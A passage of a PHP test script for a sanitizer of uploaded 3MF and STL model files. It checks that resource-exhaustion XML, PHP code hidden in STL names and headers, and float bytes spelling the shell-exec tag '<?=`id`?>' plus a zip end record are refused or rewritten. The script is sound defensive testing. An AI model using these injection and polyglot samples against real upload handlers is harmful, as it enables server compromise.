	fwrite( $fh, substr( model( tet() ), 0, -strlen( '</resources><build><item objectid="1"/></build></model>' ) ) );
	$per = max( 1, (int) ( 65536 / strlen( $chunk ) ) );
	for ( $i = 0; $i < $count; $i += $per ) {
		fwrite( $fh, str_repeat( $chunk, min( $per, $count - $i ) ) );
	}
	fwrite( $fh, '</resources><build><item objectid="1"/></build></model>' );
	fclose( $fh );
	$path = tempnam( sys_get_temp_dir(), 'check' );
	$zip  = new ZipArchive();
	$zip->open( $path, ZipArchive::OVERWRITE );
	$zip->addFromString( '[Content_Types].xml', SUPERSLICE_3MF_FIXED['[Content_Types].xml'] );
	$zip->addFile( $xml, '3D/3dmodel.model' );
	$zip->close();
	$bytes = file_get_contents( $path );
	unlink( $xml );
	unlink( $path );
	return $bytes;
}

/** Turned away, or rebuilt, within $seconds of CPU and, where PHP can measure it (8.2 and up), 64 MB more memory. */
function bounded( $what, $in, $refused, $seconds ) {
	$use   = getrusage();
	$start = memory_get_usage();
	$reset = function_exists( 'memory_reset_peak_usage' );
	if ( $reset ) {
		memory_reset_peak_usage();
	}
	$out  = clean( $in, $why );
	$end  = getrusage();
	$cpu  = $end['ru_utime.tv_sec'] + $end['ru_utime.tv_usec'] / 1e6 + $end['ru_stime.tv_sec'] + $end['ru_stime.tv_usec'] / 1e6 - $use['ru_utime.tv_sec'] - $use['ru_utime.tv_usec'] / 1e6 - $use['ru_stime.tv_sec'] - $use['ru_stime.tv_usec'] / 1e6;
	$grew = $reset ? ( memory_get_peak_usage() - $start ) / MB_IN_BYTES : 0;
	check( $refused === ( false === $out ) && $cpu < $seconds && $grew < 64, sprintf( '%s (%.2f MB): %s in %.1f s of CPU, %s', $what, strlen( $in ) / MB_IN_BYTES, false === $out ? "turned away ($why)" : 'rebuilt', $cpu, $reset ? sprintf( '%.0f MB more memory', $grew ) : 'memory not measured' ) );
}

$half = (int) ( SUPERSLICE_3MF_NODES / 2 );
bounded( ( $half - 1000 ) . ' empty elements, read twice inside the node budget', padded( '<a/>', $half - 1000 ), false, 15 );
bounded( ( $half + 1000 ) . ' empty elements, past the node budget on the second read', padded( '<a/>', $half + 1000 ), true, 15 );
bounded( SUPERSLICE_3MF_NODES . ' empty elements in another namespace', padded( '<x:a xmlns:x="urn:x"/>', SUPERSLICE_3MF_NODES ), true, 15 );
$text = '<metadata name="a">' . str_repeat( 'a', MB_IN_BYTES ) . '</metadata>';
bounded( 'text past the unzipped budget on the second read', padded( $text, (int) ( SUPERSLICE_3MF_UNZIPPED / MB_IN_BYTES / 2 ) + 8 ), true, 15 );
bounded( 'text past the unzipped budget on the first read', padded( $text, (int) ( SUPERSLICE_3MF_UNZIPPED / MB_IN_BYTES ) + 8 ), true, 15 );
$chain = tet();
for ( $i = 2; $i <= SUPERSLICE_3MF_SHAPES / 2; $i++ ) {
	$chain .= '<object id="' . $i . '" type="model"><components><component objectid="' . ( $i - 1 ) . '" transform="1 0 0 0 1 0 0 0 1 0 0 0.001"/></components></object>';
}
bounded( 'a component chain ' . ( SUPERSLICE_3MF_SHAPES / 2 ) . ' deep, at the shapes cap', package( model( $chain, '<item objectid="' . ( SUPERSLICE_3MF_SHAPES / 2 ) . '"/>' ) ), false, 15 );
bounded( ( SUPERSLICE_3MF_SHAPES - 1 ) . ' build items of one object, at the shapes cap', package( model( tet(), str_repeat( '<item objectid="1" transform="1 0 0 0 1 0 0 0 1 0 0 0"/>', SUPERSLICE_3MF_SHAPES - 1 ) ) ), false, 15 );

/* STL: rewritten from the triangles alone. */

$box    = superslice_box_stl();
$binary = superslice_clean_stl( $box );
check( false !== $binary && 84 + 12 * 50 === strlen( $binary ) && 12 === unpack( 'V', substr( $binary, 80, 4 ) )[1], 'ASCII STL box: rewritten as binary with 12 triangles' );
check( superslice_clean_stl( $binary ) === $binary, 'binary STL: rewriting it again gives the same bytes' );
$big = superslice_clean_stl( $box, 2 );
check( false !== $big && array( 80.0, 60.0, 0.0 ) === array_slice( array_values( unpack( 'g12', substr( $big, 84, 48 ) ) ), 6, 3 ), 'STL scaled by 2: coordinates doubled' );
$named = str_replace( 'solid box', 'solid ' . $php, $box );
$out   = superslice_clean_stl( $named );
check( false !== $out && false === strpos( $out, 'system(' ) && ! superslice_has_code( $out ), 'ASCII STL with PHP in its solid name: rewritten without it' );
$out = superslice_clean_stl( str_pad( $php, 80, ' ' ) . substr( $binary, 80 ) );
check( false !== $out && false === strpos( $out, 'system(' ) && 0 === strpos( $out, 'Superslice' ), 'binary STL with PHP in its header: rewritten with our own header' );
check( false === superslice_clean_stl( $php ) && false === superslice_clean_stl( '' ), 'PHP or nothing named .stl: turned away' );

// Float bytes chosen to spell a short PHP tag at each place in a float, and a zip end record, across two triangles.
$record = function ( $at, $text ) {
	$r = str_repeat( pack( 'g', 1.5 ), 12 );
	return substr_replace( $r, $text, $at, strlen( $text ) ) . "\0\0";
};
$spelled = '';
foreach ( array( 12, 13, 14, 15, 30 ) as $at ) {
	$spelled .= $record( $at, '<?=`id`?>' );
}
$spelled .= $record( 20, "PK\x05\x06" );
$spelled  = str_repeat( ' ', 80 ) . pack( 'V', 6 ) . $spelled;
$out      = superslice_clean_stl( $spelled );
check( false !== $out && false === strpos( $out, '<?' ) && false === strpos( $out, "PK\x05\x06" ) && ! superslice_has_code( $out ), 'binary STL with floats spelling <?= and a zip end record: rewritten without either' );
$near = false !== $out && strlen( $out ) === strlen( $spelled );
for ( $t = 0; $near && $t < 6; $t++ ) {
	$a = array_values( unpack( 'g12', substr( $spelled, 84 + 50 * $t, 48 ) ) );
	$b = array_values( unpack( 'g12', substr( $out, 84 + 50 * $t, 48 ) ) );
	for ( $i = 0; $i < 12; $i++ ) {
		$near = $near && abs( $a[ $i ] - $b[ $i ] ) <= abs( $a[ $i ] ) / 128;
	}
}
check( $near, 'binary STL with spelled floats: every coordinate within 1/128 of itself' );
check( false !== $out && superslice_clean_stl( $out ) === $out, 'binary STL with spelled floats: rewriting it again gives the same bytes' );
$many = superslice_clean_stl( str_repeat( ' ', 80 ) . pack( 'V', 0x3F3C ) . str_repeat( substr( $binary, 84, 50 ), 0x3F3C ) );
check( false !== $many && 0x3F3D === unpack( 'V', substr( $many, 80, 4 ) )[1] && false === strpos( $many, '<?' ), 'binary STL whose triangle count spells <?: an empty triangle added' );

check( ! $warnings, 'no PHP warning or notice while cleaning' . ( $warnings ? ': ' . implode( ' | ', array_unique( $warnings ) ) : '' ) );
check( ! glob( superslice_files_dir() . '/superslice*' ), 'no temp file left in ' . superslice_files_dir() );

printf( "\n%d checks, %d failed (PHP %s, libzip %s, libxml %s)\n", $checks, $failed, PHP_VERSION, ZipArchive::LIBZIP_VERSION, LIBXML_DOTTED_VERSION );
exit( $failed ? 1 : 0 );
